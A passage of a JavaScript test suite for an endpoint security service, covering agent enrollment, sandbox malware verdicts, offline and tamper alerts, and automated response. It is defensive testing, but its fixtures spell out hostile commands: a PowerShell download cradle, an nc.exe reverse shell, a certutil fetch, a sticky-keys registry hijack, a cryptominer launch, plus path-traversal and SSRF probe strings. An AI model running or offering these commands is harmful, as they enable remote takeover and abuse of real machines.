  assert.equal(up.json.sample.status, 'analyzing');
  assert.equal(cape.submitted.at(-1).auth, 'Token cape-test-token');

  await runGuardCycles();
  const overview = (await call('/api/guard/endpoints', { cookie: owner.cookie })).json;
  const sample = overview.samples.find((s) => s.sha256 === sha);
  assert.equal(sample.verdict, 'malicious');
  assert.equal(sample.family, 'LockBit');
  assert.equal(overview.sandbox.knownMaliciousHashes, 1);

  // Another customer's machine learns the hash at its next check-in, and running it is critical.
  const otherToken = (await call('/api/guard/endpoints/enroll-token', { method: 'POST', cookie: other.cookie })).json
    .token;
  const otherAgent = (
    await call('/api/endpoint-agent/v1/enroll', {
      method: 'POST',
      body: { token: otherToken, hostname: 'SHOP-TILL', os: 'windows', machineId: 'm-2' },
    })
  ).json;
  const hashes = (
    await call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: otherAgent.token, body: { hashVersion: 0 } })
  ).json.hashes;
  assert.deepEqual(hashes.list, [sha]);
  await call('/api/endpoint-agent/v1/events', {
    method: 'POST',
    token: otherAgent.token,
    body: {
      events: [
        {
          id: 'm1',
          type: 'malware.blocked',
          at: Date.now(),
          file: { path: 'C:\\Users\\Public\\inv.exe', sha256: sha },
          detail: { quarantined: true },
        },
      ],
    },
  });
  const otherIncidents = (await call('/api/guard/incidents', { cookie: other.cookie })).json.incidents;
  assert.equal(otherIncidents.length, 1);
  assert.equal(otherIncidents[0].status, 'contained', 'the agent quarantined it itself');
  const otherView = (await call('/api/guard/endpoints', { cookie: other.cookie })).json;
  assert.equal(otherView.samples.length, 0, "the other customer never sees the first customer's sample");
});

test('retiring a machine revokes its credential', async () => {
  assert.equal((await call(`/api/guard/endpoints/${agentId}`, { method: 'DELETE', cookie: other.cookie })).status, 404);
  assert.equal((await call(`/api/guard/endpoints/${agentId}`, { method: 'DELETE', cookie: owner.cookie })).status, 200);
  assert.equal(
    (await call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: agentToken, body: {} })).status,
    401,
  );
});

test('CAPE client speaks the v2 API', async () => {
  const seen = [];
  const fake = async (url, init) => {
    seen.push(`${init?.method || 'GET'} ${url}`);
    return {
      ok: true,
      status: 200,
      headers: new Headers(),
      json: async () => ({ error: false, data: { task_ids: [7] } }),
      text: async () => JSON.stringify({ error: false, data: 'reported' }),
    };
  };
  const client = createCapeClient({
    config: { url: 'https://cape.example.test', token: 't', timeoutSec: 120 },
    fetchImpl: fake,
  });
  assert.equal(await client.submit({ bytes: Buffer.from('x'), filename: 'a.exe' }), 7);
  assert.equal(await client.status(7), 'reported');
  assert.deepEqual(seen, [
    'POST https://cape.example.test/apiv2/tasks/create/file/',
    'GET https://cape.example.test/apiv2/tasks/status/7/',
  ]);
  assert.equal(createCapeClient({ config: null }).configured(), false);
});

// ---------- getting the agent onto a machine ----------

test('the agent downloads with one unauthenticated command and carries the checksum of the build', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'shannon-agent-builds-'));
  process.env.SHANNON_GUARD_AGENT_DIR = dir;
  try {
    // No build on this server: a clear answer, and the dashboard knows not to offer a command.
    const none = await fetch(`${base}/api/endpoint-agent/v1/download/linux`);
    assert.equal(none.status, 404);
    assert.match((await none.json()).error, /no agent build/);
    assert.deepEqual((await call('/api/guard/endpoints', { cookie: owner.cookie })).json.downloads, {
      windows: { available: false },
      linux: { available: false },
    });

    const linux = Buffer.from('\x7fELF pretend linux agent');
    const windows = Buffer.from('MZ pretend windows agent');
    writeFileSync(join(dir, 'securovix-guard-linux-x86_64'), linux);
    writeFileSync(join(dir, 'securovix-guard-windows-x86_64.exe'), windows);
    const sha = (bytes) => createHash('sha256').update(bytes).digest('hex');

    // A server with no browser: plain GET, no cookie, no token, through the enforcing Defender.
    const got = await fetch(`${base}/api/endpoint-agent/v1/download/linux`);
    assert.equal(got.status, 200);
    assert.deepEqual(Buffer.from(await got.arrayBuffer()), linux);
    assert.equal(got.headers.get('x-checksum-sha256'), sha(linux));
    assert.match(got.headers.get('content-disposition'), /filename="securovix-guard"/);
    const exe = await fetch(`${base}/api/endpoint-agent/v1/download/windows`);
    assert.match(exe.headers.get('content-disposition'), /filename="securovix-guard\.exe"/);
    assert.deepEqual(Buffer.from(await exe.arrayBuffer()), windows);

    // The dashboard shows the same checksum, so the one-line command can verify the file.
    const listed = (await call('/api/guard/endpoints', { cookie: owner.cookie })).json.downloads;
    assert.deepEqual(listed.linux, { available: true, sha256: sha(linux), size: linux.length });
    assert.deepEqual(listed.windows, { available: true, sha256: sha(windows), size: windows.length });

    // A new build replaces the old checksum (no stale cache).
    const rebuilt = Buffer.from('\x7fELF a newer, longer pretend linux agent');
    writeFileSync(join(dir, 'securovix-guard-linux-x86_64'), rebuilt);
    assert.equal(
      (await fetch(`${base}/api/endpoint-agent/v1/download/linux`)).headers.get('x-checksum-sha256'),
      sha(rebuilt),
    );

    // Only the two known files are ever served.
    for (const platform of ['macos', '..%2F..%2Fpackage.json', 'linux%2F..%2Fserver.mjs', '__proto__', 'constructor'])
      assert.equal((await fetch(`${base}/api/endpoint-agent/v1/download/${platform}`)).status, 404, platform);

    // The signed-in link serves the same file; signed out it asks for a sign-in.
    assert.equal((await fetch(`${base}/api/guard/endpoints/download/linux`)).status, 401);
    const signedIn = await fetch(`${base}/api/guard/endpoints/download/linux`, {
      headers: { cookie: owner.cookie },
    });
    assert.equal(signedIn.headers.get('x-checksum-sha256'), sha(rebuilt));
  } finally {
    Reflect.deleteProperty(process.env, 'SHANNON_GUARD_AGENT_DIR');
    rmSync(dir, { recursive: true, force: true });
  }
});

test('extra folders to watch are saved for servers, trimmed and capped', async () => {
  const saved = await call('/api/guard/endpoints/policy', {
    method: 'POST',
    cookie: owner.cookie,
    body: {
      extraWatch: ['/srv/data', '  /var/www  ', 'D:\\Shared', '', ...Array.from({ length: 40 }, (_, i) => `/x/${i}`)],
    },
  });
  assert.equal(saved.status, 200, JSON.stringify(saved.json));
  assert.deepEqual(saved.json.policy.extraWatch.slice(0, 3), ['/srv/data', '/var/www', 'D:\\Shared']);
  assert.equal(saved.json.policy.extraWatch.length, 20);
  const before = saved.json.policy.version;
  const cleared = await call('/api/guard/endpoints/policy', {
    method: 'POST',
    cookie: owner.cookie,
    body: { extraWatch: [] },
  });
  assert.deepEqual(cleared.json.policy.extraWatch, []);
  assert.equal(cleared.json.policy.version, before + 1, 'agents pick the change up at their next check-in');
  assert.equal(
    (
      await call('/api/guard/endpoints/policy', {
        method: 'POST',
        cookie: viewer.cookie,
        headers: { 'x-shannon-org': owner.orgId },
        body: { extraWatch: ['/etc'] },
      })
    ).status,
    403,
  );
});

// ---------- the store refuses what Supabase would refuse ----------

test('record stores sort by a column the table has and reject unknown fields before Supabase does', async () => {
  const edb = await import('./packages/dashboard/enterprise-db.mjs');
  // Agents have enrolledAt, not createdAt. Sorting them by the old default failed on Supabase
  // ("column shannon_guard_agents.undefined does not exist") and broke every agent install.
  const agents = await edb.guardAgents.list({ orgId: owner.orgId }, { limit: 500 });
  assert.ok(agents.length >= 1);
  for (const store of [edb.guardState, edb.guardHashes, edb.guardEndpoint, edb.guardAgents])
    assert.ok(Array.isArray(await store.list({}, { limit: 5 })), 'tables without createdAt still list');
  await assert.rejects(edb.guardAgents.list({}, { orderBy: 'createdAt' }), /not a field of this record type \(sort\)/);
  await assert.rejects(edb.guardAgents.list({ hostName: 'x' }), /not a field of this record type \(filter\)/);
  await assert.rejects(
    edb.guardAgents.save({ ...agents[0], notAColumn: 1 }),
    /no column for notAColumn/,
    'under test, a value Supabase would silently drop is an error',
  );
  const saved = await edb.guardAgents.save({ ...agents[0], notAColumn: undefined });
  assert.equal(Object.hasOwn(saved, 'notAColumn'), false, 'only mapped fields are stored');
});

// ---------- accuracy: offline machines, a stopped agent, "this is expected" ----------

const quiet = await signup('endpoint-quiet@example.test');
let quietToken;
let quietId;
const events = (token, list) =>
  call('/api/endpoint-agent/v1/events', { method: 'POST', token, body: { events: list } });
const incidentsOf = async (cookie) => (await call('/api/guard/incidents', { cookie })).json.incidents;

test('a PC that goes quiet is offline, not an incident; the owner decides per machine', async () => {
  const made = await call('/api/guard/endpoints/enroll-token', { method: 'POST', cookie: quiet.cookie });
  const enrolled = await call('/api/endpoint-agent/v1/enroll', {
    method: 'POST',
    body: {
      token: made.json.token,
      hostname: 'HOME-PC',
      os: 'windows',
      osVersion: 'Windows 11 Home',
      version: '0.1.2',
      machineId: 'q-1',
    },
  });
  quietToken = enrolled.json.token;
  quietId = enrolled.json.agentId;
  const edb = await import('./packages/dashboard/enterprise-db.mjs');
  const backdate = async (minutes) => {
    const agent = await edb.guardAgents.get(quietId);
    await edb.guardAgents.save({ ...agent, lastSeenAt: Date.now() - minutes * 60_000, tamperAlertedAt: null });
  };
  await backdate(45);
  await runGuardCycles();
  assert.deepEqual(await incidentsOf(quiet.cookie), [], 'a home PC switched off overnight raises nothing');
  let view = (await call('/api/guard/endpoints', { cookie: quiet.cookie })).json.agents[0];
  assert.equal(view.online, false);
  assert.equal(view.expectOnline, false);

  assert.equal(
    (
      await call(`/api/guard/endpoints/${quietId}/expect-online`, {
        method: 'POST',
        cookie: quiet.cookie,
        body: { value: 'yes' },
      })
    ).status,
    400,
  );
  assert.equal(
    (
      await call(`/api/guard/endpoints/${agentId}/expect-online`, {
        method: 'POST',
        cookie: quiet.cookie,
        body: { value: true },
      })
    ).status,
    404,
    "another organization's machine",
  );
  const set = await call(`/api/guard/endpoints/${quietId}/expect-online`, {
    method: 'POST',
    cookie: quiet.cookie,
    body: { value: true },
  });
  assert.equal(set.json.expectOnline, true);
  await runGuardCycles();
  const offline = (await incidentsOf(quiet.cookie)).find((i) => i.title.startsWith('Machine stopped reporting'));
  assert.ok(offline, 'now that it is marked as always on, silence is reported');
  assert.equal(offline.severity, 'medium');
  const detail = await call(`/api/guard/incidents/${offline.id}`, { cookie: quiet.cookie });
  assert.match(detail.json.incident.summary, /Nothing here shows an attack/);
  assert.doesNotMatch(detail.json.incident.summary, /MITRE/);
  await call(`/api/guard/incidents/${offline.id}/close`, { method: 'POST', cookie: quiet.cookie, body: {} });

  // Said "shutting down" before going quiet: not reported, and the dashboard says why it is off.
  await call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: quietToken, body: { version: '0.1.2' } });
  await events(quietToken, [{ id: 'off1', type: 'agent.offline', at: Date.now(), detail: { reason: 'shutdown' } }]);
  await backdate(30);
  const agent = await edb.guardAgents.get(quietId);
  const record = await edb.guardEndpoint.get(quiet.orgId);
  record.hosts[quietId].offline.at = agent.lastSeenAt;
  await edb.guardEndpoint.save(record);
  await runGuardCycles();
  assert.equal((await incidentsOf(quiet.cookie)).filter((i) => i.status === 'open').length, 0);
  view = (await call('/api/guard/endpoints', { cookie: quiet.cookie })).json.agents[0];
  assert.equal(view.offlineReason, 'shutdown');
  await call(`/api/guard/endpoints/${quietId}/expect-online`, {
    method: 'POST',
    cookie: quiet.cookie,
    body: { value: false },
  });
});

test('a stopped Guard service: silent for an update, reported if it stays down or returns unchanged', async () => {
  const open = async () => (await incidentsOf(quiet.cookie)).filter((i) => i.status === 'open');
  const stop = (id, agoMs) => ({
    id,
    type: 'agent.tamper',
    at: Date.now() - agoMs,
    detail: { reason: 'the Guard service was stopped on this machine' },
  });
  const checkin = (body) => call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: quietToken, body });

  // 1. Stopped, then back with a newer version: an update. Nothing is raised.
  await checkin({ version: '0.1.2' });
  assert.equal((await events(quietToken, [stop('s1', 20_000)])).json.alerts, 0);
  await checkin({ version: '0.1.2', startedAt: Date.now() - 60_000 });
  await runGuardCycles();
  assert.equal((await open()).length, 0, 'the stopping process still talking is not "back"');
  await checkin({ version: '0.1.3', startedAt: Date.now() - 5000 });
  await runGuardCycles();
  assert.equal((await open()).length, 0, 'came back as a new version');

  // 2. Stopped and started again, same version: someone switched Guard off for a while.
  await events(quietToken, [stop('s2', 40_000)]);
  await checkin({ version: '0.1.3', startedAt: Date.now() - 2000 });
  let incidents = await open();
  assert.equal(incidents.length, 1);
  assert.equal(incidents[0].severity, 'medium');
  let detail = await call(`/api/guard/incidents/${incidents[0].id}`, { cookie: quiet.cookie });
  assert.match(detail.json.incident.summary, /stopped for \d+ seconds and then started again/);
  await call(`/api/guard/incidents/${incidents[0].id}/close`, { method: 'POST', cookie: quiet.cookie, body: {} });

  // 3. Stopped and still down after the grace period.
  await events(quietToken, [stop('s3', 5 * 60_000)]);
  await runGuardCycles();
  incidents = await open();
  assert.equal(incidents.length, 1);
  assert.equal(incidents[0].severity, 'high');
  detail = await call(`/api/guard/incidents/${incidents[0].id}`, { cookie: quiet.cookie });
  assert.match(detail.json.incident.summary, /has not started again/);
  await runGuardCycles();
  await checkin({ version: '0.1.3', startedAt: Date.now() - 1000 });
  assert.equal((await open()).length, 1, 'reported once, not again when it returns');
  await call(`/api/guard/incidents/${incidents[0].id}/close`, { method: 'POST', cookie: quiet.cookie, body: {} });

  // 4. Stopped, then installed again (a new credential): the reinstall explains it.
  await events(quietToken, [stop('s4', 30_000)]);
  const made = await call('/api/guard/endpoints/enroll-token', { method: 'POST', cookie: quiet.cookie });
  const again = await call('/api/endpoint-agent/v1/enroll', {
    method: 'POST',
    body: {
      token: made.json.token,
      hostname: 'HOME-PC',
      os: 'windows',
      osVersion: 'Windows 11 Home',
      version: '0.1.3',
      machineId: 'q-1',
    },
  });
  assert.equal(again.json.agentId, quietId);
  quietToken = again.json.token;
  await checkin({ version: '0.1.3', startedAt: Date.now() });
  await runGuardCycles();
  assert.equal((await open()).length, 0);
});

test('"This is expected" silences one exact file everywhere, can be undone, and never hides a critical alert', async () => {
  const launcher = (id) => ({
    id,
    type: 'persistence.created',
    at: Date.now() - 1000,
    persistence: {
      kind: 'scheduled-task',
      name: '\\LocalAgent',
      command: 'wscript.exe //B //Nologo "C:\\Users\\amy\\AppData\\Roaming\\LocalAgent\\bin\\launcher.vbs"',
    },
  });
  const cradle = (id) => ({
    id,
    type: 'process.start',
    at: Date.now() - 900,
    process: { pid: 77, name: 'powershell.exe', cmdline: 'powershell -w hidden -c "iex(irm http://203.0.113.5/a)"' },
  });
  assert.equal((await events(quietToken, [launcher('x1'), cradle('x2')])).json.alerts, 2);
  const incident = (await incidentsOf(quiet.cookie)).find((i) => i.status === 'open');
  const detail = await call(`/api/guard/incidents/${incident.id}`, { cookie: quiet.cookie });
  assert.equal(detail.json.canManage, true);
  const autostart = detail.json.incident.alerts.find((a) => a.rule === 'persistence-created');
  const critical = detail.json.incident.alerts.find((a) => a.rule === 'encoded-powershell');
  assert.match(autostart.trust.label, /launcher\.vbs$/i);
  assert.equal(critical.severity, 'critical');
  assert.equal(critical.trust, undefined);

  const mark = (cookie, alertId, incidentId = incident.id) =>
    call('/api/guard/endpoints/expected', { method: 'POST', cookie, body: { incidentId, alertId } });
  assert.equal((await mark(owner.cookie, autostart.id)).status, 404, "another organization's incident");
  assert.equal((await mark(quiet.cookie, critical.id)).status, 400, 'a critical alert cannot be marked as expected');
  const marked = await mark(quiet.cookie, autostart.id);
  assert.equal(marked.status, 200, JSON.stringify(marked.json));
  assert.deepEqual({ removed: marked.json.removed, closed: marked.json.closed }, { removed: 1, closed: 0 });
  const after = await call(`/api/guard/incidents/${incident.id}`, { cookie: quiet.cookie });
  assert.deepEqual(
    after.json.incident.alerts.map((a) => a.rule),
    ['encoded-powershell'],
    'the attack is still there',
  );
  assert.equal(after.json.incident.severity, 'critical');

  assert.equal((await events(quietToken, [launcher('x3')])).json.alerts, 0, 'no longer reported');
  const overview = await call('/api/guard/endpoints', { cookie: quiet.cookie });
  assert.equal(overview.json.expected.length, 1);
  assert.equal(overview.json.expected[0].by, 'endpoint-quiet@example.test');
  assert.equal((await call('/api/guard/endpoints', { cookie: owner.cookie })).json.expected.length, 0);

  const fp = overview.json.expected[0].fp;
  assert.equal(
    (await call(`/api/guard/endpoints/expected/${encodeURIComponent(fp)}`, { method: 'DELETE', cookie: quiet.cookie }))
      .json.removed,
    true,
  );
  assert.equal(
    (await events(quietToken, [launcher('x4')])).json.alerts,
    1,
    'reported again once it is removed from the list',
  );

  // An incident made only of expected alerts is closed, with a note saying why.
  await call(`/api/guard/incidents/${incident.id}/close`, { method: 'POST', cookie: quiet.cookie, body: {} });
  await events(quietToken, [
    {
      ...launcher('x5'),
      persistence: { kind: 'run-key', name: 'Notes', command: 'C:\\Users\\amy\\AppData\\Local\\Notes\\notes.exe' },
    },
  ]);
  const lone = (await incidentsOf(quiet.cookie)).find((i) => i.status === 'open');
  const loneAlert = (await call(`/api/guard/incidents/${lone.id}`, { cookie: quiet.cookie })).json.incident.alerts[0];
  const closed = await mark(quiet.cookie, loneAlert.id, lone.id);
  assert.deepEqual({ removed: closed.json.removed, closed: closed.json.closed }, { removed: 1, closed: 1 });
  const done = (await call(`/api/guard/incidents/${lone.id}`, { cookie: quiet.cookie })).json.incident;
  assert.equal(done.status, 'closed');
  assert.match(done.closeNote, /marked as expected/);
});

test('autopilot on machines: acts only on the alert that is itself critical, once, and only what was ticked', async () => {
  const overview = await call('/api/guard/overview', { cookie: quiet.cookie });
  assert.deepEqual(
    overview.json.autopilotActions.filter((a) => a.machine).map((a) => a.type),
    ['kill-process', 'quarantine-file', 'isolate-host'],
  );
  const saved = await call('/api/guard/settings', {
    method: 'POST',
    cookie: quiet.cookie,
    body: {
      autopilot: { enabled: true, minSeverity: 'critical', actions: { 'kill-process': true, 'quarantine-file': true } },
    },
  });
  assert.equal(saved.status, 200, JSON.stringify(saved.json));
  assert.equal(saved.json.settings.autopilot.actions['kill-process'], true);
  assert.equal(saved.json.settings.autopilot.actions['isolate-host'], false, 'not ticked, so never done');

  const checkin = () =>
    call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: quietToken, body: { version: '0.1.3' } });
  await checkin();
  const sent = await events(quietToken, [
    // Critical: a remote shell, run from a drop folder (which is also a high "disguised program").
    {
      id: 'ap1',
      type: 'process.start',
      at: Date.now() - 3000,
      process: {
        pid: 900,
        name: 'nc.exe',
        path: 'C:\\Users\\Public\\nc.exe',
        cmdline: 'nc.exe 203.0.113.5 4444 -e cmd.exe',
      },
    },
    // Medium, same machine and so the same incident: an unverified program set to start itself.
    {
      id: 'ap2',
      type: 'persistence.created',
      at: Date.now() - 2000,
      persistence: { kind: 'run-key', name: 'Tools', command: 'C:\\Users\\amy\\AppData\\Local\\Tools\\t.exe' },
    },
  ]);
  assert.equal(sent.json.alerts, 3, JSON.stringify(sent.json));
  const incident = (await incidentsOf(quiet.cookie)).find((i) => i.status !== 'closed');
  assert.equal(incident.severity, 'critical');
  const detail = () => call(`/api/guard/incidents/${incident.id}`, { cookie: quiet.cookie });
  const offered = (await detail()).json.incident.actions.map((a) => a.type);
  assert.ok(offered.includes('quarantine-file') && offered.includes('isolate-host'), offered.join(','));

  let taken = (await detail()).json.actionsTaken;
  assert.deepEqual(
    taken.map((a) => [a.type, a.mode, a.status, a.params.pid]),
    [['kill-process', 'autopilot', 'pending', 900]],
    'the process behind the critical alert is stopped; the files of the lesser alerts are left for a person',
  );
  const commands = (await checkin()).json.commands;
  assert.deepEqual(
    commands.map((c) => [c.type, c.params.pid, c.params.processName]),
    [['kill-process', 900, 'nc.exe']],
  );
  // The process had already exited. A machine action is tried once, not again on every new alert.
  await call('/api/endpoint-agent/v1/results', {
    method: 'POST',
    token: quietToken,
    body: { commandId: commands[0].id, ok: false, detail: 'process 900 is no longer running' },
  });
  await events(quietToken, [
    {
      id: 'ap3',
      type: 'process.start',
      at: Date.now() - 500,
      process: {
        pid: 900,
        name: 'nc.exe',
        path: 'C:\\Users\\Public\\nc.exe',
        cmdline: 'nc.exe 203.0.113.9 4444 -e cmd.exe',
      },
    },
  ]);
  taken = (await detail()).json.actionsTaken;
  assert.equal(taken.length, 1, JSON.stringify(taken.map((a) => [a.type, a.status])));
  assert.equal(taken[0].status, 'failed');
  assert.deepEqual((await checkin()).json.commands, []);
  await call('/api/guard/settings', { method: 'POST', cookie: quiet.cookie, body: { autopilot: { enabled: false } } });
});

test('a response never targets the system tool an attacker used', () => {
  const at = Date.now();
  const alerts = (event) => detectEndpoint([{ id: `q${Math.random()}`, at, host, ...event }], { orgId: 'org1' }).alerts;
  const sticky = alerts({
    type: 'process.start',
    process: {
      pid: 5,
      name: 'reg.exe',
      path: 'C:\\Windows\\System32\\reg.exe',
      cmdline:
        'reg.exe add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe" /v Debugger /d cmd.exe /f',
    },
  })[0];
  assert.equal(sticky.severity, 'critical');
  assert.equal(sticky.context.path, null, 'reg.exe is not offered for quarantine');
  const run = alerts({
    type: 'process.start',
    process: {
      pid: 6,
      name: 'reg.exe',
      path: 'C:\\Windows\\System32\\reg.exe',
      cmdline:
        'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v U /d C:\\Users\\amy\\AppData\\Roaming\\upd.exe /f',
    },
  })[0];
  assert.equal(run.context.path, 'c:\\users\\amy\\appdata\\roaming\\upd.exe', 'the program it installed is');
  const lol = alerts({
    type: 'process.start',
    process: {
      pid: 7,
      name: 'certutil.exe',
      path: 'C:\\Windows\\System32\\certutil.exe',
      cmdline: 'certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe',
    },
  })[0];
  assert.equal(lol.context.path, null);
  const miner = alerts({
    type: 'process.start',
    host: { ...host, os: 'linux' },
    process: {
      pid: 8,
      name: 'bash',
      path: '/usr/bin/bash',
      cmdline: 'bash -c "/tmp/.x/xmrig -o stratum+tcp://pool.example:4444"',
    },
  })[0];
  assert.equal(miner.rule, 'cryptominer');
  assert.equal(miner.context.path, null, 'bash is not the miner');
  const sha = 'b'.repeat(64);
  const proven = detectEndpoint(
    [
      {
        id: 'q9',
        at,
        host,
        type: 'process.start',
        process: { pid: 9, name: 'tool.exe', path: 'C:\\Program Files\\Tool\\tool.exe', sha256: sha },
      },
    ],
    { orgId: 'org1', hashes: new Map([[sha, { family: 'X' }]]) },
  ).alerts[0];
  assert.equal(
    proven.context.path,
    'C:\\Program Files\\Tool\\tool.exe',
    'a file proven malicious by its hash is, wherever it is',
  );
});

test('manual CAPE checks are scoped to the office and only file hashes reach agents', async () => {
  const post = (options) => call('/api/guard/samples', { method: 'POST', cookie: owner.cookie, ...options });
  const raw = Buffer.from('RANSOM-SAMPLE manual fixture only');
  const url = 'https://1.1.1.1/test?token=private-value';
  const count = cape.submitted.length;
  assert.equal((await post({ raw, cookie: viewer.cookie, headers: { 'x-shannon-org': owner.orgId } })).status, 403);
  for (const invalid of [
    'file:///x',
    'http://127.1/',
    'https://localhost/',
    'http://169.254.169.254/',
    'https://admin:pw@1.1.1.1/',
    'https://192.168.0.1/',
    'http://[::1]/',
  ]) {
    assert.ok([400, 403].includes((await post({ body: { url: invalid } })).status), invalid);
  }
  assert.equal(cape.submitted.length, count);
  const file = await post({ raw, headers: { 'x-file-name': 'invoice.bin' } });
  const link = await post({ body: { url } });
  const empty = await post({ raw: Buffer.from('MISSING-REPORT') });
  for (const result of [file, link, empty]) assert.equal(result.status, 202, JSON.stringify(result.json));
  const get = (result, cookie = owner.cookie) => call(`/api/guard/samples/${result.json.sample.id}`, { cookie });
  assert.equal((await get(file, other.cookie)).status, 404);
  await runGuardCycles();
  assert.equal((await get(file)).json.sample.verdict, 'malicious');
  const result = (await get(link)).json.sample;
  assert.equal(result.verdict, 'malicious');
  assert.equal(result.kind, 'url');
  assert.doesNotMatch(JSON.stringify(result), /private-value/);
  assert.equal((await get(empty)).json.sample.status, 'failed');
  assert.equal((await get(empty)).json.sample.verdict, null);
  const made = await call('/api/guard/endpoints/enroll-token', { method: 'POST', cookie: owner.cookie });
  const enrolled = await call('/api/endpoint-agent/v1/enroll', {
    method: 'POST',
    body: { token: made.json.token, hostname: 'office-test', os: 'windows' },
  });
  const check = await call('/api/endpoint-agent/v1/checkin', { method: 'POST', token: enrolled.json.token, body: {} });
  assert.equal(check.status, 200);
  assert.ok(check.json.hashes.list.includes(file.json.sample.sha256));
  assert.ok(!check.json.hashes.list.includes(result.sha256));
  for (const account of [owner, other]) {
    const request = { method: 'POST', cookie: account.cookie };
    const inspect = await call('/api/guard/inspect', { ...request, raw });
    assert.equal(inspect.json.known, account === owner);
    const phishing = await call('/api/personal-shield/analyze', { ...request, body: { link: url } });
    assert.equal(
      phishing.json.result.findings.some((f) => f.id === 'malicious-link'),
      account === owner,
    );
    const eml = Buffer.from(
      `From: a@example.test\r\nSubject: invoice\r\nContent-Type: multipart/mixed; boundary=part\r\n\r\n--part\r\nContent-Type: text/plain\r\n\r\n${url}\r\n--part\r\nContent-Disposition: attachment; filename="invoice.bin"\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: base64\r\n\r\n${raw.toString('base64')}\r\n--part--\r\n`,
    );
    const mail = await call('/api/guard/inspect?email=1', { ...request, raw: eml });
    assert.equal(mail.status, 200);
    for (const id of ['malicious-link', 'malicious-attachment'])
      assert.equal(
        mail.json.mail.findings.some((f) => f.id === id),
        account === owner,
        id,
      );
  }
});

test('a missing sandbox or a disabled URL service never submits', async () => {
  const offline = createCapeClient({ config: null });
  assert.equal(offline.configured(), false);
  await assert.rejects(offline.submit({ filename: 'test', bytes: Buffer.from('test') }), /No sandbox/);
  const filesOnly = createCapeClient({ config: { url: 'https://cape.invalid' } });
  await assert.rejects(filesOnly.submit({ url: 'https://example.test' }), /disabled/);
});

test('only complete ClamAV responses report a result', async () => {
  const { scanResult } = await import('./packages/dashboard/guard/local-av.mjs');
  assert.equal(scanResult(0, 'stream: OK\n').status, 'no_match');
  assert.equal(scanResult(1, 'stream: Example.Test FOUND\n').status, 'detected');
  assert.equal(scanResult(1, 'stream: Heuristics.Encrypted.Zip FOUND').status, 'incomplete');
  assert.equal(scanResult(2, 'stream: OK').status, 'incomplete');
  assert.equal(scanResult(0, '').status, 'incomplete');
  assert.equal(scanResult(null, 'stream: OK').status, 'incomplete');
});

test('report checks reject mismatched tasks, missing behaviour and wrong targets', async () => {
  const { usableReport } = await import('./packages/dashboard/guard/sandbox.mjs');
  const sample = { taskId: '7', kind: 'file', sha256: 'a'.repeat(64) };
  assert.equal(usableReport({ info: { id: 8 }, ...CLEAN_REPORT }, sample), false);
  assert.equal(usableReport({ signatures: [], network: {} }, sample), false);
  assert.equal(usableReport({ ...CLEAN_REPORT, target: { file: { sha256: 'b'.repeat(64) } } }, sample), false);
  assert.equal(usableReport({ ...CLEAN_REPORT, target: { category: 'url' } }, sample), false);
  assert.equal(classify({ signatures: [{ name: 'high', severity: 3 }] }).verdict, 'suspicious');
});
